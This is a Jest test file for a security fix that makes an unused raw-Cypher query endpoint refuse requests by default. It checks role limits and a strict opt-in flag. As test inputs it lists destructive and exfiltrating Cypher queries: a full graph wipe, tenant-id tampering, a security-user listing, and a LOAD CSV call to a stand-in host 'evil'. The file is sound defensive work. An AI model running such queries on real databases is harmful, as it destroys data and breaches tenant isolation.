/**
 * Issue #1147: POST /api/v1/graph/query executed a caller-supplied Cypher
 * string verbatim —
 *
 *     const { query, params } = req.body;
 *     const result = await graphDatabaseService.runCypherQuery(query, params || {});
 *
 * — behind hasRole(['super_admin','admin','founder','manager',
 * 'service_provider']), so ordinary per-company roles were admitted.
 *
 * WHY NO AMOUNT OF SCOPING FIXES THIS
 *
 * Every other finding in this area is "a handler reads a record without
 * checking whose it is", closable with an ownership comparison. This one is
 * categorically different: a caller who writes their own Cypher is not
 * constrained by a filter applied in a sibling handler. There is no record to
 * compare, no id to validate, no result set to post-filter. The query IS the
 * request.
 *
 * WHAT THIS CHANGE DOES, AND DELIBERATELY DOES NOT DO
 *
 * #1147 recommends deleting the whole graph stack, and its reasoning is sound
 * — nothing mounts it, it cannot even load (neo4j-driver is absent since
 * Phase 6 removed Neo4j), and deletion is the only outcome that cannot be
 * reactivated by accident. But that issue explicitly declined to make the call
 * unilaterally because whether the graph feature is abandoned or merely paused
 * is a product decision. That reasoning applies identically here, so this does
 * NOT delete anything.
 *
 * It makes the endpoint fail closed instead. The landmine #1147 describes is
 * that the hole activates on a one-line change: someone adding the route to
 * app.js and the driver to package.json turns on an arbitrary-query endpoint
 * reachable by `manager`, with no further review step. After this change that
 * person gets a 403 and an explanation, not a live Cypher console — and that
 * property holds whether or not they ever read this issue.
 *
 * The guard is deliberately NOT keyed on "is the route mounted" or "is the
 * driver installed", because both of those are exactly the conditions that
 * change when the landmine fires. It refuses unconditionally unless an
 * operator has explicitly opted in via ALLOW_RAW_CYPHER_QUERY, which is unset
 * everywhere.
 *
 * #1147 also warns about the #1094 shape — a visible control stopping a
 * reviewer from looking further. That risk became concrete: PR #1399 scoped
 * the sibling endpoints in this same file for #1103/#1131, so the file now
 * reads as hardened. This closes the hole that would otherwise sit in the
 * middle of it.
 */
process.env.SKIP_DB_SETUP = 'true';

// neo4j-driver is not installed — Phase 6 (#34) removed Neo4j. The controller
// cannot load in production at all, which is one of #1147's four
// exposure-is-nil proofs. Stubbed virtually so the guard itself can be tested:
// the point is that the guard must hold WHEN the driver comes back, not that it
// is currently absent.
jest.mock('neo4j-driver', () => ({
  driver: jest.fn(() => ({ session: jest.fn(), close: jest.fn() })),
  auth: { basic: jest.fn() },
  types: {},
  int: (n) => n,
}), { virtual: true });

jest.mock('../../services/graphDatabaseService');

const fs = require('fs');
const path = require('path');
const graphDatabaseService = require('../../services/graphDatabaseService');
const controller = require('../../controllers/graphAnalyticsController');

const repoRoot = path.resolve(__dirname, '../..');

/** Every role the route admits, including the platform one. */
const ROLES = ['super_admin', 'admin', 'founder', 'manager', 'service_provider'];

function build(role, body = {}) {
  const req = { user: { userId: 'u1', role, companyId: 'COMP-OWN' }, body, params: {}, query: {} };
  const res = {
    statusCode: null,
    payload: null,
    status(c) { this.statusCode = c; return this; },
    json(p) { this.payload = p; return this; },
  };
  return { req, res };
}

beforeEach(() => {
  jest.clearAllMocks();
  graphDatabaseService.runCypherQuery = jest.fn().mockResolvedValue({ records: [], executionTime: 1 });
  delete process.env.ALLOW_RAW_CYPHER_QUERY;
});

afterEach(() => {
  delete process.env.ALLOW_RAW_CYPHER_QUERY;
});

describe('#1147 the raw-Cypher endpoint refuses by default', () => {
  it.each(ROLES)('refuses a %s and executes nothing', async (role) => {
    const { req, res } = build(role, { query: 'MATCH (n) RETURN n' });

    await controller.runCypherQuery(req, res);

    expect(res.statusCode).toBe(403);
    // The assertion that matters: not merely a 403, but that no query ran.
    expect(graphDatabaseService.runCypherQuery).not.toHaveBeenCalled();
  });

  it('refuses even a query that looks harmless', async () => {
    const { req, res } = build('founder', { query: 'RETURN 1' });

    await controller.runCypherQuery(req, res);

    expect(res.statusCode).toBe(403);
    expect(graphDatabaseService.runCypherQuery).not.toHaveBeenCalled();
  });

  it.each([
    'MATCH (n) DETACH DELETE n',
    'MATCH (d:Document) RETURN d.companyId, d',
    'CALL db.labels()',
    'MATCH (n) SET n.companyId = "COMP-ATTACKER"',
    'LOAD CSV FROM "http://evil/x" AS row RETURN row',
    'CALL dbms.security.listUsers()',
  ])('refuses the destructive or exfiltrating query %p', async (query) => {
    const { req, res } = build('manager', { query });

    await controller.runCypherQuery(req, res);

    expect(res.statusCode).toBe(403);
    expect(graphDatabaseService.runCypherQuery).not.toHaveBeenCalled();
  });

  it('says why, so whoever hits it is pointed at the decision rather than the symptom', async () => {
    const { req, res } = build('admin', { query: 'RETURN 1' });

    await controller.runCypherQuery(req, res);

    const body = JSON.stringify(res.payload);
    expect(body).toMatch(/1147/);
  });

  it('refuses before validating the query, so an empty body is also refused', async () => {
    // The pre-existing 400 for a missing query must not become a way to learn
    // whether the endpoint is live.
    const { req, res } = build('founder', {});

    await controller.runCypherQuery(req, res);

    expect(res.statusCode).toBe(403);
    expect(graphDatabaseService.runCypherQuery).not.toHaveBeenCalled();
  });
});

describe('#1147 the guard does not depend on the conditions that change when the landmine fires', () => {
  it('still refuses when the route file exists and the driver is loadable', async () => {
    // Both are true in this test environment: graphAnalyticsRoutes.js is on
    // disk and neo4j-driver resolves (stubbed). If the guard were keyed on
    // "unmounted" or "driver missing" it would be open here — which is exactly
    // the state the repo enters when someone resumes the feature.
    expect(fs.existsSync(path.join(repoRoot, 'routes/v1/graphAnalyticsRoutes.js'))).toBe(true);
    // The driver is satisfiable here — the virtual mock stands in for it, which
    // is the whole point: `require('neo4j-driver')` succeeds, so the controller
    // and its service graph load exactly as they would once the dependency is
    // reinstated. (require.resolve is deliberately not used: it consults the
    // filesystem and bypasses the mock, so it would report absence even though
    // the module loads.)
    expect(() => require('neo4j-driver')).not.toThrow();
    expect(typeof controller.runCypherQuery).toBe('function');

    const { req, res } = build('manager', { query: 'MATCH (n) RETURN n' });
    await controller.runCypherQuery(req, res);

    expect(res.statusCode).toBe(403);
    expect(graphDatabaseService.runCypherQuery).not.toHaveBeenCalled();
  });

  it('is not satisfied by NODE_ENV', async () => {
    const original = process.env.NODE_ENV;
    try {
      process.env.NODE_ENV = 'development';
      const { req, res } = build('founder', { query: 'RETURN 1' });

      await controller.runCypherQuery(req, res);

      // A development-only escape hatch would be an escape hatch in any
      // environment where NODE_ENV is set loosely, which is most of them.
      expect(res.statusCode).toBe(403);
    } finally {
      process.env.NODE_ENV = original;
    }
  });
});

describe('#1147 the opt-in exists, is explicit, and is off everywhere', () => {
  it('a non-platform role is refused even with the flag set', async () => {
    process.env.ALLOW_RAW_CYPHER_QUERY = 'true';
    const { req, res } = build('manager', { query: 'RETURN 1' });

    await controller.runCypherQuery(req, res);

    // The flag re-enables an operator tool, not a tenant-facing feature. The
    // roles the route admits include four company-scoped ones, and an
    // arbitrary-query console must never be one of their capabilities.
    expect(res.statusCode).toBe(403);
    expect(graphDatabaseService.runCypherQuery).not.toHaveBeenCalled();
  });

  it('a platform role may run a query only with the flag explicitly set', async () => {
    process.env.ALLOW_RAW_CYPHER_QUERY = 'true';
    const { req, res } = build('super_admin', { query: 'RETURN 1' });

    await controller.runCypherQuery(req, res);

    expect(res.statusCode).toBe(200);
    expect(graphDatabaseService.runCypherQuery).toHaveBeenCalled();
  });

  it('a truthy-looking but non-affirmative flag value does not enable it', async () => {
    for (const value of ['false', '0', 'no', 'off', '', 'maybe']) {
      jest.clearAllMocks();
      process.env.ALLOW_RAW_CYPHER_QUERY = value;
      const { req, res } = build('super_admin', { query: 'RETURN 1' });

      await controller.runCypherQuery(req, res);

      expect(res.statusCode).toBe(403);
      expect(graphDatabaseService.runCypherQuery).not.toHaveBeenCalled();
    }
  });

  it('the flag is not set in any committed environment file or config', () => {
    // If this ever fails, someone has shipped the opt-in rather than setting it
    // deliberately in one environment.
    const candidates = [
      '.env.example', '.env.sample', '.env.test', 'railway.json', 'railway.toml',
      'docker-compose.yml', 'Dockerfile',
    ];
    for (const rel of candidates) {
      const p = path.join(repoRoot, rel);
      if (!fs.existsSync(p)) continue;
      expect(fs.readFileSync(p, 'utf8')).not.toMatch(/ALLOW_RAW_CYPHER_QUERY\s*[:=]\s*["']?(true|1|yes|on)/i);
    }
  });
});

describe('#1147 the dead-code status is unchanged by this fix', () => {
  it('app.js still does not mount graphAnalyticsRoutes', () => {
    const appSrc = fs.readFileSync(path.join(repoRoot, 'app.js'), 'utf8');
    // This change makes the endpoint safe to mount; it does not mount it.
    // Whether the graph feature should exist remains #1147's open product
    // question, and deleting the stack is still the stronger answer.
    expect(appSrc).not.toMatch(/graphAnalyticsRoutes/);
  });

  it('neo4j-driver is still absent from package.json', () => {
    const pkg = JSON.parse(fs.readFileSync(path.join(repoRoot, 'package.json'), 'utf8'));
    const deps = { ...(pkg.dependencies || {}), ...(pkg.devDependencies || {}) };
    expect(deps['neo4j-driver']).toBeUndefined();
  });
});
